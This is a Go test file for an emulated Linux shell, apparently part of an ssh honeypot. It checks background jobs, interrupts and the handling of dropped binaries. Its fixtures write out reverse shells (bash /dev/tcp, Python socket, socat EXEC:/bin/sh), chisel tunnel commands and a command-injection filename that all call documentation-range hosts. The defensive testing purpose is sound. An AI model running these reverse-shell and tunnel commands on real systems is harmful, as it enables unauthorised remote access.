package shell

import (
	"regexp"
	"strings"
	"testing"
	"time"
)

// live runs lines one after another at an ssh login's terminal, carrying the session and the
// overlay between them as the server does.
type live struct {
	t    *testing.T
	base *Host
	sess Session
	ch   map[string]Change
}

func newLive(t *testing.T, h *Host) *live {
	return &live{t: t, base: h, sess: Session{Cwd: "/var/lib/postgresql", Aliases: map[string]string{}, From: "198.51.100.20", Port: 50122,
		Since: time.Now().Add(-time.Minute).Unix()}, ch: map[string]Change{}}
}

func (l *live) run(line string) ExecResult {
	h := l.base.Clone()
	h.Apply(l.ch)
	s := l.sess
	r := Exec(ExecRequest{Host: h, Line: line, Sess: &s})
	for p, c := range r.Files {
		l.ch[p] = c
	}
	l.sess = r.Sess
	return r
}

func TestJobsAndBackgroundRuns(t *testing.T) {
	h := testHost(t)
	h.Tools = linuxTools(t)
	drop(h, "/var/lib/postgresql/upd", mkELF(62, "", nil, "\x00https://203.0.113.9:8443/x\x00"))
	drop(h, "/var/lib/postgresql/chisel", mkELF(62, "", nil, "github.com/jpillora/chisel"))
	drop(h, "/var/lib/postgresql/rev.sh", []byte("#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"))
	l := newLive(t, h)

	// $! is the job's pid, and kill $! ends it.
	r := l.run("./upd & echo pid=$!; kill $!; echo $?")
	m := regexp.MustCompile(`^\[1\] (\d+)\n`).FindStringSubmatch(r.Stderr)
	if m == nil || r.Stdout != "pid="+m[1]+"\n0\n" || !strings.Contains(r.Stderr, "[1]+  Terminated              ./upd\n") {
		t.Fatalf("$!: %q %q", r.Stdout, r.Stderr)
	}
	// Job numbers go on from the jobs still running; jobs lists them; %n names them.
	l.run("./upd &")
	r = l.run("./upd 203.0.113.50 4444 & jobs; echo $!")
	if !strings.HasPrefix(r.Stderr, "[2] ") || !strings.Contains(r.Stdout, "[1]-  Running                 ./upd &\n[2]+  Running                 ./upd 203.0.113.50 4444 &\n") {
		t.Fatalf("jobs: %q %q", r.Stdout, r.Stderr)
	}
	// Its command line's address is dialled too; top lists it; the listener of a server mode stays.
	l.run("./chisel server -p 9001 --reverse &")
	r = l.run("ss -tanp | grep -c 203.0.113.50:4444; top -bn1 | grep -c ' upd$'; ss -tlnp | grep 9001")
	if !strings.HasPrefix(r.Stdout, "1\n2\nLISTEN 0      4096         0.0.0.0:9001") || !strings.Contains(r.Stdout, `users:(("chisel",pid=`) {
		t.Fatalf("later line: %q %q", r.Stdout, r.Stderr)
	}
	r = l.run("kill %1; kill %7; echo $?")
	if r.Stdout != "1\n" || !strings.Contains(r.Stderr, "-bash: kill: %7: no such job\n") || !strings.Contains(r.Stderr, "[1]   Terminated              ./upd\n") {
		t.Fatalf("kill %%n: %q %q", r.Stdout, r.Stderr)
	}
	// A shell job that connects out holds nothing up and shows its connect in ss.
	r = l.run("./rev.sh & sleep 1; ss -tanp | grep 4444")
	if r.Sleep > 2 || strings.Contains(r.Stderr, "timed out") || !strings.Contains(r.Stdout, "SYN-SENT") || !strings.Contains(r.Stdout, "203.0.113.9:4444") {
		t.Fatalf("shell job: %q %q %v", r.Stdout, r.Stderr, r.Sleep)
	}
	// A job that ends at once is reported done before the prompt.
	if r = l.run("true &"); !regexp.MustCompile(`^\[\d\] \d+\n\[\d\][+ ]  Done                    true\n$`).MatchString(r.Stderr) {
		t.Fatalf("done: %q", r.Stderr)
	}
	// nohup on the terminal says where the output goes, and makes nohup.out.
	if r = l.run("nohup ./upd & ls nohup.out"); !strings.Contains(r.Stderr, "nohup: ignoring input and appending output to 'nohup.out'\n") || r.Stdout != "nohup.out\n" {
		t.Fatalf("nohup: %q %q", r.Stdout, r.Stderr)
	}
	// A new login: the jobs of the last one have no terminal and are not its jobs.
	l.sess.Since++
	if r = l.run("jobs; ps aux | grep '[.]/upd' | awk '{print $7}' | sort -u"); r.Stdout != "?\n" {
		t.Fatalf("new login: %q %q", r.Stdout, r.Stderr)
	}
}

func TestForegroundToolsEndWithInterrupt(t *testing.T) {
	h := testHost(t)
	h.Tools = linuxTools(t)
	drop(h, "/var/lib/postgresql/chisel", mkELF(62, "", nil, "github.com/jpillora/chisel"))
	drop(h, "/var/lib/postgresql/socat", mkELF(62, "", nil, "socat by Gerhard Rieger and contributors"))
	l := newLive(t, h)
	r := l.run("./chisel client 203.0.113.9:8000 R:socks; echo $?")
	if r.Stdout != "^C\n130\n" || r.Sleep != 23 || !strings.Contains(r.Stderr, "client: Connecting to ws://203.0.113.9:8000") {
		t.Fatalf("client: %q %q %v", r.Stdout, r.Stderr, r.Sleep)
	}
	if r = l.run("ps aux | grep -c '[c]hisel'"); r.Stdout != "0\n" {
		t.Fatalf("interrupted program left running: %q", r.Stdout)
	}
	if r = l.run("./chisel --version; ./chisel | head -2; ./socat -V | head -3"); r.Sleep != 0 || r.Stdout != "1.13.0\n\n  Usage: chisel [options] <command>\n"+
		"socat by Gerhard Rieger and contributors - see www.dest-unreach.org\nsocat version 1.7.4.1 on Mar 25 2022 09:51:32\n   running on Linux version "+h.kernelBuild()+", release "+h.Release()+", machine x86_64\n" {
		t.Fatalf("version: %q %v", r.Stdout, r.Sleep)
	}
	// Redirected, a terminal's colours and ^C do not reach the file.
	if r = l.run("./socat TCP:203.0.113.9:4444 EXEC:/bin/sh > out.txt 2>&1; echo $?; cat out.txt"); r.Stdout != "130\n" {
		t.Fatalf("socat redirected: %q %q", r.Stdout, r.Stderr)
	}
}

func TestDroppedProgramEdges(t *testing.T) {
	h := testHost(t)
	h.NoexecTmp = true
	h.Tools = linuxTools(t)
	home := "/var/lib/postgresql/"
	upd := mkELF(62, "", nil, "\x00https://203.0.113.9:8443/x\x00")
	drop(h, "/tmp/x", upd)
	drop(h, home+"upd", upd)
	drop(h, home+"crlf.sh", []byte("#!/bin/bash\r\necho hi\r\n"))
	drop(h, home+"rev.py", []byte("#!/usr/bin/python3\nimport socket,os\ns=socket.socket()\ns.connect((\"203.0.113.9\",4444))\nos.dup2(s.fileno(),0)\n"))
	drop(h, home+"lp", mkELF(62, "", nil, ""))
	drop(h, home+"linpeas.sh", []byte("#!/bin/sh\n# LinPEAS-ng by carlospolop\necho INTERPRETED\n"))
	i386 := mkELF(3, "", nil, "")
	i386[4] = 1
	drop(h, home+"i386", i386)
	for _, c := range []struct{ cmd, out, err string }{
		{"cd; bash ./upd; echo $?", "126\n", "./upd: ./upd: cannot execute binary file\n"},
		{"cd; . ./upd; echo $?", "126\n", "-bash: .: ./upd: cannot execute binary file\n"},
		{"cd; timeout 5 ./upd; echo $?", "124\n", ""},
		{"nohup /tmp/x; echo $?", "126\n", "nohup: failed to run command '/tmp/x': Permission denied\n"},
		{"timeout 9 /tmp/x; echo $?", "126\n", "timeout: failed to run command ‘/tmp/x’: Permission denied\n"},
		{"env /tmp/nope; echo $?", "127\n", "env: ‘/tmp/nope’: No such file or directory\n"},
		{"cd; ./crlf.sh; echo $?", "126\n", "-bash: ./crlf.sh: /bin/bash^M: bad interpreter: No such file or directory\n"},
		{"cd; /lib64/ld-linux-x86-64.so.2 ./i386; echo $?", "127\n", "./i386: error while loading shared libraries: ./i386: wrong ELF class: ELFCLASS32\n"},
		{"cd; ./rev.py; echo $?", "1\n", "Traceback (most recent call last):\n  File \"./rev.py\", line 4, in <module>\n    s.connect((\"203.0.113.9\",4444))\nTimeoutError: [Errno 110] Connection timed out\n"},
		{"cd; ./lp; echo $?", "1\n", ""}, // a binary named like a script's short name is no linpeas
		{"cd; cat linpeas.sh | sh 2>/dev/null | grep -c INTERPRETED", "0\n", ""},
		{"cd; umask 077; echo hi > a; chmod +x a; ls -l a | cut -c1-10", "-rwx------\n", ""},
		{"cd; cp /tmp/x ./x2; ls -l x2 | cut -c1-10; ./x2; echo $?", "-rwx------\n1\n", ""}, // the source's mode less the umask (077)
		{"cd; cp /bin/bash ./b; ./b -c id", "uid=112(postgres) gid=121(postgres) groups=121(postgres),120(ssl-cert)\n", ""},
		{"echo hi > /tmp/zz; cat /var/tmp/zz; ls -ld /var/tmp | awk '{print $5}'", "hi\n80\n", ""},
	} {
		o := bash(h.Clone(), c.cmd)
		if o.Stdout != c.out || o.Stderr != c.err {
			t.Errorf("%s: %q %q", c.cmd, o.Stdout, o.Stderr)
		}
	}
	if o := bash(h.Clone(), "cd; ./rev.py"); len(o.Runs) != 1 || strings.Join(o.Runs[0].Dial, ",") != "203.0.113.9:4444" {
		t.Errorf("python runs: %+v", o.Runs)
	}
	if o := bash(h.Clone(), "cd; cp /bin/ls ./l; ./l -d /"); o.Stdout != "/\n" || len(o.Runs) != 0 || o.Files[home+"l"].Exe != nil {
		t.Errorf("a copy of ls: %q %+v", o.Stdout, o.Runs)
	}
	// df lists its mounts in the mount table's order.
	o := bash(h.Clone(), "df | awk 'NR>1{print $6}'; echo --; awk '{print $2}' /proc/mounts")
	df, mounts, _ := strings.Cut(o.Stdout, "--\n")
	i := 0
	ms := strings.Fields(mounts)
	for _, m := range strings.Fields(df) {
		for i < len(ms) && ms[i] != m {
			i++
		}
		if i == len(ms) {
			t.Fatalf("df's %s is out of the mount table's order:\n%s\n%s", m, df, mounts)
		}
	}
	// A crafted file name never drives the emulated commands a profile runs.
	drop(h, home+"x';touch INJECTED;'y", mkELF(62, "", nil, "GCONV_PATH=."))
	if o := bash(h.Clone(), `cd; ./"x';touch INJECTED;'y"; ls INJECTED`); !strings.Contains(o.Stderr, "No such file") {
		t.Errorf("pwnkit path: %q %q", o.Stdout, o.Stderr)
	}
}

func TestPgrepFlags(t *testing.T) {
	h := testHost(t)
	drop(h, "/var/lib/postgresql/x", mkELF(62, "", nil, ""))
	o := bash(h, "cd; ./x & ./x & pgrep -x x; echo --; pgrep -n x; pgrep -o -x x")
	lines := strings.Split(strings.TrimSpace(o.Stdout), "\n")
	if len(lines) != 5 || lines[2] != "--" || lines[3] != lines[1] || lines[4] != lines[0] {
		t.Fatalf("%q", o.Stdout)
	}
}

// The scan is linear and bounded: crafted runs cost no more than a few hundred milliseconds.
func TestInspectIsBoundedInTime(t *testing.T) {
	for _, p := range []string{"a.", "1.2.3.4.", "a-b.c-d.", "http://a"} {
		start := time.Now()
		Inspect([]byte("MZ" + strings.Repeat(p, 8<<20/len(p))))
		if d := time.Since(start); d > 400*time.Millisecond {
			t.Errorf("%q: %v", p, d)
		}
	}
}
